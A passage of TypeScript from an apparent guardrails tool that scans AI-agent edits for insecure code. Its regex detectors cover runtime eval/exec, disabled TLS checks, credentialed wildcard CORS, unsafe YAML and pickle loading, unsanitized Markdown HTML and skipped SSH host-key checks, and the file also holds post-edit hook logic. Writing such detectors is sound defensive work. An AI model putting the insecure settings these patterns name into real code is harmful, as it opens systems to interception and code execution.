}

/**
 * `eval`/`new Function` in JS and `eval`/`exec` in Python, on anything but a literal. A literal is
 * code the author wrote and could have written inline; anything else is a string assembled at run
 * time and executed with the program's full authority. A method (`redis.eval`, `self.exec`) and a
 * Python definition (`def exec(self, ...)`) are not the builtin and never match.
 */
export function dynamicCodeExecution(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    const call = python ? /(?<![.\w])(eval|exec)\s*\(/g : /(?<![.\w$])(eval)\s*\(|\bnew\s+(Function)\s*\(/g;
    for (const m of content.matchAll(call)) {
        const line = lineOfOffset(content, m.index);
        const text = lines[line - 1]!;
        if (COMMENT_LINE.test(text) || /enigma:/.test(text) || text.length > MINIFIED_LINE) continue;
        // A CALL sits where an expression can start. Anything else is prose that happens to say
        // "eval (" - a docstring, a description string, a regex literal naming the pattern.
        const lead = content.slice(content.lastIndexOf("\n", m.index - 1) + 1, m.index);
        if (!(python ? CALL_LEAD_PY : CALL_LEAD_JS).test(lead) || insideStringOnLine(lead, python)) continue;
        const open = m.index + m[0].length - 1;
        const args = callArguments(content, open, python);
        if (!args.trim()) continue;
        // `eval(script: string): Promise<T>` or `eval(src) {` declares a method; it does not call the builtin.
        if (/^\s*[:{]/.test(content.slice(open + args.length + 2, open + args.length + 40))) continue;
        // Every argument a plain literal: the code is fixed at authoring time.
        let rest = args;
        let literalOnly = true;
        while (rest.trim()) {
            const lit = readStringLiteral(rest, 0, python);
            if (!lit || lit.interpolated) { literalOnly = false; break; }
            rest = rest.slice(lit.end).replace(/^\s*,?/, "");
        }
        if (literalOnly) continue;
        out.push({ line, detail: `${m[1] ?? m[2]} on a value built at run time` });
    }
    return out;
}

/** Transport-security opt-outs, per language. */
const INSECURE_TLS_JS = /\brejectUnauthorized\s*:\s*false\b|\bNODE_TLS_REJECT_UNAUTHORIZED\b["'\]]?\s*[:=]\s*["']?0\b|\bstrictSSL\s*:\s*false\b/;
const INSECURE_TLS_PY = /\bverify\s*=\s*False\b|\bssl\._create_unverified_context\s*\(|\bcert_reqs\s*=\s*(?:ssl\.)?CERT_NONE\b|\bverify_mode\s*=\s*(?:ssl\.)?CERT_NONE\b|\bcheck_hostname\s*=\s*False\b/;
/** A Python module whose `verify=` keyword is the certificate check. */
const PY_HTTP_CLIENT = /^\s*(?:import|from)\s+(?:requests|httpx|urllib3|aiohttp)\b/m;
/** A connection to this machine: nobody can sit between the two ends, so verification buys nothing. */
const LOOPBACK_HINT = /loopback|localhost|127\.0\.0\.1|::1|isLocal/i;
/** The opt-out read from a setting the operator controls, rather than hardcoded. */
const TLS_OPERATOR_TOGGLE = /\w*(?:rejectUnauthorized|verifySsl|verifyTls|insecure|allowSelfSigned|selfSigned|skipVerify)\w*\s*(?:===?|!==?)\s*(?:false|true)\b/i;

/**
 * TLS certificate verification switched off. The loopback case is left alone (a man in the middle
 * needs a middle), a Python `def f(verify=False)` is a parameter rather than a call, and in JS a
 * match inside a string literal (a copy-paste snippet a page SHOWS the user) is text, not config.
 */
export function insecureTls(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    if (python && !PY_HTTP_CLIENT.test(content) && !/\bssl\b/.test(content)) return [];
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (COMMENT_LINE.test(text) || /enigma:/.test(text) || LOOPBACK_HINT.test(text)) continue;
        const m = (python ? INSECURE_TLS_PY : INSECURE_TLS_JS).exec(text);
        if (!m) continue;
        if (python && /^\s*(?:async\s+)?def\s/.test(text)) continue;
        if (python && /^verify\s*=/.test(m[0]) && !PY_HTTP_CLIENT.test(content)) continue;
        if (!python && ((text.slice(0, m.index).match(/(?<!\\)`/g)?.length ?? 0) % 2 === 1)) continue;
        // An operator's explicit opt-out (`config.tlsRejectUnauthorized === false ? {...}`) is a
        // decision someone made in configuration, not a default this code imposes.
        if (TLS_OPERATOR_TOGGLE.test(text)) continue;
        // `check_hostname = False` and `verify_mode = CERT_NONE` on consecutive lines are ONE opt-out.
        if (out.length && out[out.length - 1]!.line === i) continue;
        out.push({ line: i + 1, detail: m[0].replace(/\s+/g, " ") });
    }
    return out;
}

/** An allowed origin that admits every site: a literal `*`, a reflect-anything flag, or the request's own Origin echoed back. */
const CORS_ANY_ORIGIN_JS = /\borigin\s*:\s*(?:["'`]\*["'`]|true\b)|Access-Control-Allow-Origin["'`]\s*,\s*(?:["'`]\*["'`]|(?:req|request|ctx\.request|ctx|c\.req)\.(?:headers\.origin|headers\[["']origin["']\]|header\(\s*["']origin["']\s*\)|get\(\s*["']origin["']\s*\)))/i;
const CORS_CREDENTIALS_JS = /\bcredentials\s*:\s*true\b|Access-Control-Allow-Credentials["'`]\s*,\s*["'`]?true\b/i;
const CORS_ANY_ORIGIN_PY = /\ballow_origins\s*=\s*\[\s*["']\*["']\s*\]|\ballow_origin_regex\s*=\s*r?["']\.\*["']/;
const CORS_CREDENTIALS_PY = /\ballow_credentials\s*=\s*True\b/;
/** How far apart the origin and the credentials flag may sit and still be one CORS configuration. */
const CORS_WINDOW = 12;

/**
 * A CORS policy that admits every origin AND sends credentials. With the cors middleware's
 * `origin: true`, an echoed request Origin, or Starlette's `allow_origins=["*"]` (which echoes the
 * Origin once credentials are on), any site the user visits can make authenticated requests and
 * READ the responses; with a literal `*` the browser refuses the pair and the credentialed calls
 * silently fail. Both are wrong, and the two halves must sit within CORS_WINDOW lines of each
 * other, so a public wildcard endpoint beside a separate, properly scoped credentialed one in the
 * same file is not reported. Flask-CORS's `CORS(app, supports_credentials=True)` with no origins
 * given defaults to `*` and is caught on its own line.
 */
export function credentialedAnyOrigin(content: string, file: string): { line: number; detail: string; }[] {
    const python = /\.py$/i.test(file);
    const lines = content.split("\n");
    const out: { line: number; detail: string; }[] = [];
    const any = python ? CORS_ANY_ORIGIN_PY : CORS_ANY_ORIGIN_JS;
    const creds = python ? CORS_CREDENTIALS_PY : CORS_CREDENTIALS_JS;
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (COMMENT_LINE.test(text) || /enigma:/.test(text)) continue;
        if (python && /\bCORS\s*\([^)]*supports_credentials\s*=\s*True/.test(text) && !/\b(?:origins|resources)\s*=/.test(text)) {
            out.push({ line: i + 1, detail: "supports_credentials with the default origins (*)" });
            continue;
        }
        if (!any.test(text)) continue;
        const near = lines.slice(Math.max(0, i - CORS_WINDOW), i + CORS_WINDOW + 1);
        // Only an UNCONDITIONAL credentials flag. A middleware that sets the header under
        // `if (credentials)` is a library leaving the pairing to its caller, not making it.
        const credLine = (l: string, k: number, all: string[]): boolean => !COMMENT_LINE.test(l) && creds.test(l)
            && !/\bif\s*\(\s*[\w.]*credentials\b/i.test(`${all[k - 1] ?? ""}\n${l}`);
        if (!near.some(credLine)) continue;
        out.push({ line: i + 1, detail: "every origin, with credentials" });
    }
    return out;
}

/** PyYAML imported (ruamel's `YAML().load` is a safe round-trip loader and shares the method name). */
const PYYAML_IMPORT = /^\s*(?:import\s+yaml\b|from\s+yaml\s+import\b)/m;
/** A pickle-family payload whose bytes arrive from outside the process: a request, a socket, a queue, a cache, base64. */
const PICKLE_FROM_OUTSIDE = /\b(?:c?[Pp]ickle|_pickle|dill|cloudpickle)\.loads\s*\(\s*[^)]*(?:request|\.recv|\.content|\.body|payload|message|b64decode|redis|\.get\(|cookie)/;

/**
 * Deserialisers that construct arbitrary objects, fed data that is not the program's own:
 * `yaml.load` without a safe loader (or with `Loader=yaml.Loader`/`UnsafeLoader`) and
 * `yaml.unsafe_load` under PyYAML, and a pickle-family `loads` of bytes that visibly came from a
 * request, a socket, a message, a cache or base64. A pickle of a local file the program wrote
 * itself (a model checkpoint, a cached index) is how that library is meant to be used, and is left
 * alone.
 */
export function unsafeDeserialization(content: string): { line: number; detail: string; }[] {
    const out: { line: number; detail: string; }[] = [];
    const yaml = PYYAML_IMPORT.test(content) && !/ruamel/.test(content);
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (COMMENT_LINE.test(text) || /enigma:/.test(text)) continue;
        if (yaml && /\byaml\.unsafe_load(?:_all)?\s*\(/.test(text)) { out.push({ line: i + 1, detail: "yaml.unsafe_load" }); continue; }
        if (yaml && /\byaml\.load(?:_all)?\s*\(/.test(text)) {
            const loader = /\bLoader\s*=\s*([\w.]+)/.exec(text);
            if (!loader || /^(?:yaml\.)?(?:Unsafe)?Loader$/.test(loader[1]!)) { out.push({ line: i + 1, detail: loader ? `yaml.load with ${loader[1]}` : "yaml.load without a safe Loader" }); continue; }
        }
        if (PICKLE_FROM_OUTSIDE.test(text)) out.push({ line: i + 1, detail: "unpickling bytes that came from outside the process" });
    }
    return out;
}

/** A Markdown renderer that passes raw HTML through (always, or with the named option on). */
const RAW_HTML_MARKDOWN = /from\s+["'](?:marked|showdown|snarkdown|mammoth)["']|(?:require|import)\(\s*["'](?:marked|showdown|snarkdown|mammoth)["']\s*\)/;
const OPT_IN_HTML_MARKDOWN = /from\s+["'](?:markdown-it|remarkable|micromark)["']|require\(\s*["'](?:markdown-it|remarkable|micromark)["']\s*\)/;
const MARKDOWN_HTML_ON = /\bhtml\s*:\s*true\b|allowDangerousHtml\s*:\s*true\b/;
/** Evidence the HTML is cleaned before it is inserted. */
const HTML_SANITIZER = /DOMPurify|dompurify|sanitize|\bxss\b|insane|rehype-sanitize/i;
/** The sinks that parse a string as markup. */
const HTML_SINK = /dangerouslySetInnerHTML|\bv-html\s*=|\{@html\s|\.innerHTML\s*=(?!=)/;

/**
 * Markdown rendered to HTML and inserted as markup with nothing cleaning it in between. Narrowed to
 * the renderers that pass raw HTML through (marked, showdown and snarkdown always; markdown-it,
 * remarkable and micromark only with their HTML option on), because that is the one case the file
 * itself proves: a bare `dangerouslySetInnerHTML` is just as often the escaped output of a syntax
 * highlighter or an icon's static SVG, and reporting those would train the gate away.
 */
export function unsanitizedMarkdownHtml(content: string): { line: number; detail: string; }[] {
    const raw = RAW_HTML_MARKDOWN.test(content) || (OPT_IN_HTML_MARKDOWN.test(content) && MARKDOWN_HTML_ON.test(content));
    if (!raw || HTML_SANITIZER.test(content)) return [];
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (COMMENT_LINE.test(text) || /enigma:/.test(text)) continue;
        if (HTML_SINK.test(text)) out.push({ line: i + 1, detail: "rendered Markdown inserted as HTML, unsanitized" });
    }
    return out;
}

// --- overlays: a floating panel that stays inside the box that clips it ------------------

/** The Radix primitives that render a floating panel, and the part that portals it. */
const RADIX_OVERLAY_MODULE = /^@radix-ui\/react-(?:select|dropdown-menu|popover|tooltip|context-menu|hover-card|menubar)$/;
const RADIX_UMBRELLA_PARTS = new Set(["Select", "DropdownMenu", "Popover", "Tooltip", "ContextMenu", "HoverCard", "Menubar"]);

/**
 * A Radix overlay whose `Content` is rendered where it is declared instead of through its `Portal`.
 * The panel then lives inside every ancestor's box: an `overflow: hidden`/`auto` container or a
 * dialog body clips it, and a transformed or z-indexed ancestor traps it under its neighbours -
 * which is exactly the dropdown or tooltip that vanishes inside a modal. Namespace imports
 * (`import * as PopoverPrimitive from "@radix-ui/react-popover"`) and the `radix-ui` umbrella
 * package (`import { Popover } from "radix-ui"`) are both read, and a file that renders the
 * matching `<X.Portal` anywhere is left alone: the wrapper may portal a sibling part.
 */
export function radixContentWithoutPortal(content: string): { line: number; detail: string; }[] {
    const aliases = new Set<string>();
    for (const m of content.matchAll(/import\s*\*\s*as\s+(\w+)\s+from\s*["']([^"']+)["']/g)) {
        if (RADIX_OVERLAY_MODULE.test(m[2]!)) aliases.add(m[1]!);
    }
    for (const m of content.matchAll(/import\s*\{([^}]*)\}\s*from\s*["']radix-ui["']/g)) {
        for (const part of m[1]!.split(",")) {
            const [orig, alias] = part.trim().split(/\s+as\s+/).map((s) => s.trim());
            if (orig && RADIX_UMBRELLA_PARTS.has(orig)) aliases.add(alias || orig);
        }
    }
    const out: { line: number; detail: string; }[] = [];
    if (!aliases.size) return out;
    const lines = content.split("\n");
    for (const alias of aliases) {
        if (new RegExp(`<\\s*${alias}\\.Portal\\b`).test(content)) continue;
        const tag = new RegExp(`<\\s*${alias}\\.Content\\b`);
        for (let i = 0; i < lines.length; i++) {
            const text = lines[i]!;
            if (COMMENT_LINE.test(text) || /enigma:/.test(text)) continue;
            if (tag.test(text)) { out.push({ line: i + 1, detail: `${alias}.Content with no ${alias}.Portal` }); break; }
        }
    }
    return out;
}

/** A module the project owns: relative, a subpath import, or a path alias. */
const INTERNAL_MODULE = /^\.|^#|^[@~]\//;

/**
 * Modules contributing more than `max` named bindings to one file. Counts are aggregated per
 * module across every statement, so two half-sized imports of the same module still add up.
 * A statement carrying an `enigma:` note is a deliberate exception and clears its module.
 */
export function wideNamedImports(content: string, max: number): { line: number; module: string; count: number; }[] {
    const per = new Map<string, { count: number; line: number; allowed: boolean; }>();
    for (const m of content.matchAll(NAMED_IMPORT)) {
        const mod = m[2]!;
        if (!INTERNAL_MODULE.test(mod)) continue;
        const entry = per.get(mod) ?? { count: 0, line: content.slice(0, m.index).split("\n").length, allowed: false };
        entry.count += m[1]!.split(",").filter((s) => s.trim()).length;
        if (m[0].includes("enigma:")) entry.allowed = true;
        per.set(mod, entry);
    }
    return [...per]
        .filter(([, v]) => !v.allowed && v.count > max)
        .map(([module, v]) => ({ line: v.line, module, count: v.count }));
}

/** Merged dependency map (deps + devDeps + optional/peer) of a project's package.json, or null. */
function readPkgDeps(root: string): Record<string, string> | null {
    try {
        const pkg = JSON.parse(readFileSync(join(root, "package.json"), "utf8"));
        return { ...pkg.dependencies, ...pkg.devDependencies, ...pkg.optionalDependencies, ...pkg.peerDependencies };
    } catch { return null; }
}

/**
 * Translate a simple glob to an anchored RegExp (`**` crosses separators, `*` within a
 * segment, `?` one non-separator char; a no-slash glob matches the basename anywhere).
 * enigma: duplicated from guard.ts:globToRegExp on purpose - this engine must stay
 * import-free so dist/guardrails.js runs standalone in any repo. Keep the two in sync.
 */
function globToRegExp(glob: string, ignoreCase = false): RegExp {
    const esc = glob.replace(/[.+^${}()|[\]\\]/g, "\\$&");
    const body = esc.replace(/\*\*/g, " ").replace(/\*/g, "[^/]*").replace(/ /g, ".*").replace(/\?/g, "[^/]");
    return new RegExp(glob.includes("/") ? `^${body}$` : `(^|/)${body}$`, ignoreCase ? "i" : "");
}

/**
 * globToRegExp, memoised. The turn-end sweep runs every rule's globs against every file a change
 * touched, so the same handful of patterns was being recompiled hundreds of times per turn. The
 * compiled form is stateless here (no "g" flag, so no lastIndex), which is what makes it shareable.
 */
const globCache = new Map<string, RegExp>();
export function globRe(glob: string, ignoreCase = false): RegExp {
    const key = `${ignoreCase ? "i" : "s"}:${glob}`;
    let re = globCache.get(key);
    if (!re) { re = globToRegExp(glob, ignoreCase); globCache.set(key, re); }
    return re;
}

/** The user-wide guardrails config file (custom rules + disabled built-in ids). ENIGMA_GUARDRAILS_CONFIG relocates it (tests/advanced use). */
function guardrailsConfigPath(): string {
    return process.env.ENIGMA_GUARDRAILS_CONFIG || join(homedir(), ".enigma-guardrails.json");
}

/** A JSON rule entry is usable only if it has the fields its scope needs. */
function isValidRule(r: unknown): r is GuardrailRule {
    const x = r as Partial<GuardrailRule>;
    if (!x || typeof x.id !== "string" || !Array.isArray(x.files) || typeof x.message !== "string") return false;
    if (x.severity !== "block" && x.severity !== "warn") return false;
    if (x.scope === "file") return typeof x.pattern === "string";
    if (x.scope === "project") return typeof x.check === "string";
    return false;
}

/**
 * Effective rule set: the built-ins minus any the user disabled, plus the user's own
 * custom rules. A missing/malformed config just yields the built-ins - a hand-edited
 * file never throws. Self-contained: one best-effort JSON read, no enigma imports.
 */
export function loadRules(): GuardrailRule[] {
    let disabled: string[] = [];
    let custom: GuardrailRule[] = [];
    try {
        const raw = JSON.parse(readFileSync(guardrailsConfigPath(), "utf8"));
        if (Array.isArray(raw.disabled)) disabled = raw.disabled.filter((s: unknown) => typeof s === "string");
        if (Array.isArray(raw.rules)) custom = raw.rules.filter(isValidRule);
    } catch { /* no config -> built-ins only */ }
    const off = new Set(disabled);
    return [...BUILTIN_RULES.filter((r) => !off.has(r.id)), ...custom];
}

/** Nearest ancestor dir of `file` that looks like a project root (package.json / .git / .enigma.json), or null. */
export function findProjectRoot(file: string): string | null {
    let dir = dirname(resolve(file));
    for (let i = 0; i < 40; i++) {
        const isProj = existsSync(join(dir, "package.json")) || existsSync(join(dir, ".enigma.json"));
        let hasGit = false;
        try { hasGit = statSync(join(dir, ".git")).isDirectory(); } catch { /* none */ }
        if (isProj || hasGit) return dir;
        const parent = dirname(dir);
        if (parent === dir) break;
        dir = parent;
    }
    return null;
}

/**
 * Run every applicable rule against one file's content. `projectRoot` may be null (project rules
 * then skip).
 *
 * `stage` decides which rules apply. At "edit" (the post-edit hook and the commit backstop) a
 * diff-stage rule is skipped: it is written for code a change ADDED, and running it over a whole
 * file would report a repository's existing code as a violation of the current turn. At "diff"
 * EVERY rule runs, because the turn-end sweep is also the second chance for anything the model was
 * told about mid-turn and did not fix - including the warnings the post-edit hook can only print.
 *
 * `rules` is passed in by a caller that checks MANY files, so the config file behind loadRules() is
 * read once for the batch instead of once per file.
 */
export function checkFile(file: string, content: string, projectRoot: string | null, stage: Stage = "edit", rules: GuardrailRule[] = loadRules()): Finding[] {
    const norm = file.replace(/\\/g, "/");
    const out: Finding[] = [];
    for (const rule of rules) {
        if (stage === "edit" && rule.stage === "diff") continue;
        if (!rule.files.some((g) => globRe(g, rule.ignoreFileCase).test(norm))) continue;
        if (rule.excludeFiles?.some((g) => globRe(g, rule.ignoreFileCase).test(norm))) continue;
        const base = { ruleId: rule.id, severity: rule.severity, file: norm, message: rule.message, skill: rule.skill };
        if (rule.scope === "file" && rule.maxBytes) {
            const bytes = Buffer.byteLength(content, "utf8");
            if (bytes > rule.maxBytes) out.push({ ...base, message: `${rule.message} (${bytes} bytes, budget ${rule.maxBytes})` });
        } else if (rule.scope === "file" && rule.maxNamedImports) {
            for (const w of wideNamedImports(content, rule.maxNamedImports)) {
                out.push({ ...base, line: w.line, message: `${rule.message} (${w.count} bindings from "${w.module}", budget ${rule.maxNamedImports})` });
            }
        } else if (rule.scope === "file" && rule.fileCheck) {
            const check = FILE_CHECKS[rule.fileCheck];
            for (const hit of check ? check(content, file) : []) {
                out.push({ ...base, line: hit.line, message: `${rule.message} (${hit.detail})` });
            }
        } else if (rule.scope === "file" && rule.pattern) {
            // "X without Y": if the mitigation regex is present anywhere, the rule does not apply.
            if (rule.absent) { try { if (new RegExp(rule.absent, "i").test(content)) continue; } catch { /* bad absent regex: ignore the guard */ } }
            let re: RegExp;
            // `?? "i"` (not `||`) so an explicit flags: "" means case-SENSITIVE (e.g. to tell a
            // lowercase DOM <input> from a capitalized <Input> component); undefined -> "i".
            try { re = new RegExp(rule.pattern, (rule.flags ?? "i").replace(/g/g, "")); } catch { continue; }
            const lines = content.split("\n");
            for (let i = 0; i < lines.length; i++) {
                // Skip comment lines so a pattern mentioned in a comment never false-positives
                // (covers //, #, *, /* JSDoc, -- SQL, <!-- HTML - the common line-comment prefixes).
                if (COMMENT_LINE.test(lines[i]!)) continue;
                if (re.test(lines[i]!)) out.push({ ...base, line: i + 1 });
            }
        } else if (rule.scope === "project" && rule.check && projectRoot) {
            const check = PROJECT_CHECKS[rule.check];
            if (check && check(projectRoot)) out.push({ ...base });
        }
    }
    return out;
}

/** Format findings as a compact, model-facing block. */
export function formatFindings(findings: Finding[]): string {
    return findings.map((f) => {
        const tag = f.severity === "block" ? "MUST FIX" : "SUGGESTED";
        const loc = f.line ? `:${f.line}` : "";
        const skill = f.skill ? ` [${f.skill}]` : "";
        return `${tag} ${f.file}${loc} (${f.ruleId})${skill}: ${f.message}`;
    }).join("\n");
}

/** Check a single file path directly (used by `enigma guardrails check <file>`). Returns findings. */
export function checkPath(file: string, stage: Stage = "edit"): Finding[] {
    let content: string;
    try { content = readFileSync(file, "utf8"); } catch { return []; }
    if (content.includes("\0")) return [];
    return checkFile(file, content, findProjectRoot(file), stage);
}

/** Run git for a probe. Returns null when the command FAILED, which empty output cannot express. */
function gitProbe(cwd: string, args: string[]): string | null {
    try { return execFileSync("git", args, { cwd, encoding: "utf8", maxBuffer: 32 * 1024 * 1024, stdio: ["ignore", "pipe", "ignore"], windowsHide: true }); }
    catch { return null; }
}

/** A `git diff -U0` hunk header. Group 1/2 are the range in the file as it stands on disk. */
const DIFF_HUNK = /^@@ -\d+(?:,\d+)? \+(\d+)(?:,(\d+))? @@/;

/**
 * Which of `file`'s lines differ from HEAD, as a predicate, or null when git cannot say.
 *
 * FAILING SAFE IS THE WHOLE POINT, because the caller repairs what this admits: a line the change
 * cannot be PROVEN to have touched is never eligible, since rewriting one would put code the agent
 * never wrote into someone else's diff. An untracked file is new in its entirety, so every line of
 * it qualifies; anything else that cannot be resolved - no repository, a git that failed, no HEAD
 * to diff against - yields null and nothing is repaired.
 */
function changedLineFilter(file: string): ((line: number) => boolean) | null {
    const cwd = dirname(file);
    // `--untracked-files=all`, not the default: git collapses a wholly untracked directory to a
    // single `?? src/` entry, and a brand-new file inside one would then read as tracked-and-clean.
    const status = gitProbe(cwd, ["-c", "core.quotepath=false", "status", "--porcelain", "--untracked-files=all", "--", file]);
    if (status === null) return null;
    if (/^\?\?/m.test(status)) return () => true;
    const diff = gitProbe(cwd, ["diff", "-U0", "HEAD", "--", file]);
    if (diff === null) return null;
    const changed = new Set<number>();
    for (const line of diff.split("\n")) {
        const hunk = DIFF_HUNK.exec(line);
        if (!hunk) continue;
        const start = Number(hunk[1]);
        // A hunk header omits the count when it is 1.
        const count = hunk[2] === undefined ? 1 : Number(hunk[2]);
        for (let i = 0; i < count; i++) changed.add(start + i);
    }
    return (line) => changed.has(line);
}

/**
 * What the DIFF-stage rules find on the lines this file has actually changed: the findings the
 * post-edit hook may REPAIR and never reports.
 *
 * A diff-stage rule is written for code a change added, and this hook sees a whole file - which is
 * why its findings stay with the turn-end sweep, the one component that knows which lines the
 * change added. But a fixer is not a report: it costs no message and no turn, and the file here is
 * dirty by construction (the agent just wrote it), so repairing it now is a plain edit to work in
 * flight rather than a write that leaves a commit disagreeing with the working tree.
 */
function repairableDiffFindings(file: string): Finding[] {
    const rules = loadRules().filter((r) => r.stage === "diff");
    if (!rules.length) return [];
    const changed = changedLineFilter(file);
    if (!changed) return [];
    let content: string;
    try { content = readFileSync(file, "utf8"); } catch { return []; }
    if (content.includes("\0")) return [];
    // A hand-authored rule is user input, and this runs after every edit the agent makes: a bad
    // one must cost the repair, never the tool call.
    try { return checkFile(file, content, findProjectRoot(file), "diff", rules).filter((f) => f.line && changed(f.line)); }
    catch { return []; }
}

/**
 * Post-edit hook entry. Given a Claude/opencode PostToolUse payload (`tool_input.file_path`)
 * - passed in, or read from stdin when omitted - scans that file and returns the process
 * exit code: 2 when any BLOCK violation is found (stderr fed back to the model), else 0.
 * WARN violations are printed to stdout (advisory) and never block.
 *
 * It REPORTS at the edit stage and REPAIRS at both, and that split is deliberate: a diff-stage
 * finding belongs to the turn-end sweep, which knows whether the change added its line, while a
 * diff-stage FIX belongs here, where the file is already dirty and the fixes are already announced.
 */
export function runGuardrailsHook(payload?: string): number {
    let file: string | undefined;
    try { file = JSON.parse(payload ?? readFileSync(0, "utf8"))?.tool_input?.file_path; } catch { /* no/invalid payload */ }
    if (!file || typeof file !== "string") return 0;
    // Only what the change touched is the model's to answer for. A legacy file that already broke a
    // rule on a line nobody edited would otherwise block every edit to it, and its fixer would rewrite
    // code the agent never wrote. No git to ask means no way to tell, so the whole file still counts;
    // a finding with no line (a file-size budget) has nothing to scope and counts too.
    const changed = changedLineFilter(file);
    const touched = (f: Finding): boolean => !changed || !f.line || changed(f.line);
    const found = checkPath(file).filter(touched);
    const repairable = [...found, ...repairableDiffFindings(file)];
    if (!repairable.length) return 0;
    // Repair what code can repair first: the model is only told about what is left. Re-checked at
    // the DIFF stage, or every diff-stage finding would drop out of the re-check and a repair that
    // did not actually clear its finding would be recorded as a success.
    const { fixed } = applyFixes(file, repairable, "diff");
    if (fixed.length) process.stdout.write(`enigma guardrails (fixed)\n${fixed.map((f) => `${f.file}:${f.line} (${f.ruleId})`).join("\n")}\n`);
    recordFindings(fixed, "fixed");
    // Re-derived from disk at the edit stage - the stage this hook reports at - and only when a
    // fixer actually rewrote something; otherwise the first scan still describes the file.
    const findings = fixed.length ? checkPath(file).filter(touched) : found;
    if (!findings.length) return 0;
    const warns = findings.filter((f) => f.severity === "warn");
    const blocks = findings.filter((f) => f.severity === "block");
    recordFindings(warns, "warned");
    recordFindings(blocks, "blocked");
    if (warns.length) process.stdout.write(`enigma guardrails (suggestions)\n${formatFindings(warns)}\n`);
    if (blocks.length) {
        process.stderr.write(`enigma guardrails\n${formatFindings(blocks)}\nFix the above before continuing.\n`);
        return 2;
    }
    return 0;
}

// --- audit classes: the shapes behind the vulnerabilities an audit found in agent-written code --

/** A line these checks never judge: a comment, an escape-hatch marker, or a minified bundle. */
function auditSkipLine(text: string): boolean {
    return COMMENT_LINE.test(text) || /enigma:/.test(text) || text.length > MINIFIED_LINE;
}

/** Inside a JS template literal opened earlier on the line: a snippet shown to the user, not code. */
function insideTemplateOnLine(lead: string): boolean {
    return ((lead.match(/(?<!\\)`/g)?.length ?? 0) % 2) === 1;
}

/** Request input, read straight off the request: Express/Koa/Hono/Next/Nuxt in JS, Flask/Django/Starlette in Python. */
const REQUEST_INPUT_JS = /\b(?:req|request|ctx\.request|ctx|c\.req|event)\.(?:query|body|params)\b(?:\.[\w$]+|\[[^\]]+\])*|\b(?:searchParams|nextUrl\.searchParams|url\.searchParams|query|params|formData|form)\.get\(\s*["'`][^"'`]+["'`]\s*\)|\bc\.req\.query\(\s*["'`][^"'`]+["'`]\s*\)|\bgetQuery\(\s*event\s*\)(?:\.[\w$]+)?|\buseSearchParams\(\)\.get\(/;
const REQUEST_INPUT_PY = /\brequest\.(?:args|GET|POST|form|query_params|values|json)(?:\.get\(\s*["'][^"']+["']|\[\s*["'][^"']+["']\s*\])/;

/** Names bound straight from request input (no validator on the way), with the line each was bound on. */
function namesFromInput(lines: string[], input: RegExp): Map<string, number> {
    const names = new Map<string, number>();
    lines.forEach((text, i) => {
        if (COMMENT_LINE.test(text)) return;
        let m = /^\s*(?:const|let|var)?\s*([A-Za-z_$][\w$]*)\s*(?::\s*[\w<>| ]+)?=(?!=)\s*(.+)$/.exec(text);
        if (m && input.test(m[2]!) && !/safe|saniti|valid|allow|same|normali[sz]e|parse\w*\(/i.test(m[2]!.replace(input, ""))) names.set(m[1]!, i);
        m = /^\s*(?:const|let|var)\s*\{([^}]+)\}\s*=\s*(?:await\s+)?(?:req|request|ctx\.request|c\.req)\.(?:query|body|params)\b\s*;?\s*$/.exec(text);
        if (m) {
            for (const part of m[1]!.split(",")) {
                const name = part.split(/[:=]/).pop()!.trim();
                if (/^[A-Za-z_$][\w$]*$/.test(name)) names.set(name, i);
            }
        }
    });
    return names;
}

/** The name reaches line `sink` unchecked: bound at most 40 lines above, and no condition between the two reads it. */
function reachesUnchecked(lines: string[], name: string, bound: number, sink: number): boolean {
    if (bound > sink || sink - bound > 40) return false;
    const id = name.replace(/\$/g, "\\$");
    const guard = new RegExp(`\\b(?:if|elif|unless|assert)\\b[^\\n]*\\b${id}\\b|\\b${id}\\b[^\\n]*\\?[^\\n]*:`);
    for (let k = bound + 1; k < sink; k++) if (guard.test(lines[k]!)) return false;
    return true;
}

/** What follows a sink's opening paren names request input, directly or through a name bound from it. */
function argumentFromInput(arg: string, input: RegExp, names: Map<string, number>, lines: string[], line: number): boolean {
    if (new RegExp(`^(?:new URL\\(\\s*)?(?:${input.source})`).test(arg)) return true;
    const name = /^(?:new URL\(\s*)?([A-Za-z_$][\w$]*)\s*(?:[,)]|\?\?|\|\||;|\.(?:toString|href)\b|\bor\b|$)/.exec(arg)?.[1];
    return Boolean(name && names.has(name) && reachesUnchecked(lines, name, names.get(name)!, line));
}

// SSH: a host key nobody verifies.
const SSH_HOST_KEY_OFF = [
    /StrictHostKeyChecking\s*[= ]\s*["']?no\b/i,
    /UserKnownHostsFile\s*[= ]\s*["']?\/dev\/null/i,
    /\bhostVerifier\s*[:=]\s*(?:async\s*)?(?:\([^)]*\)|[\w$]+)\s*=>\s*(?:\{\s*return\s+)?(?:true|!0)\b/,
    /\bhostVerifier\s*[:=]\s*(?:async\s+)?function\s*[\w$]*\s*\([^)]*\)\s*\{\s*return\s+(?:true|!0)\b/,
    /set_missing_host_key_policy\s*\(\s*(?:paramiko\.)?(?:client\.)?(?:AutoAddPolicy|WarningPolicy)\b/,
    // asyncssh's keyword in a call (`known_hosts=None,`), not a variable that is filled in below it.
    /\bknown_hosts\s*=\s*None\s*[,)]/,
    /\bssh\.InsecureIgnoreHostKey\s*\(/,
];

/**
 * An SSH connection that accepts whatever host key the server presents: OpenSSH's
 * `StrictHostKeyChecking=no` / `UserKnownHostsFile=/dev/null`, ssh2's `hostVerifier: () => true`,
 * paramiko's AutoAddPolicy/WarningPolicy, asyncssh's `known_hosts=None`, Go's InsecureIgnoreHostKey.
 * Whoever answers on the path gets the password or the key exchange. `accept-new` (trust on first
 * use) is not reported. A `placeholder` showing the flag to a user is not code.
 */
export function unverifiedSshHostKey(content: string): { line: number; detail: string; }[] {
    const out: { line: number; detail: string; }[] = [];
    const lines = content.split("\n");
    for (let i = 0; i < lines.length; i++) {
        const text = lines[i]!;
        if (auditSkipLine(text) || /\bplaceholder\s*[=:]/i.test(text)) continue;
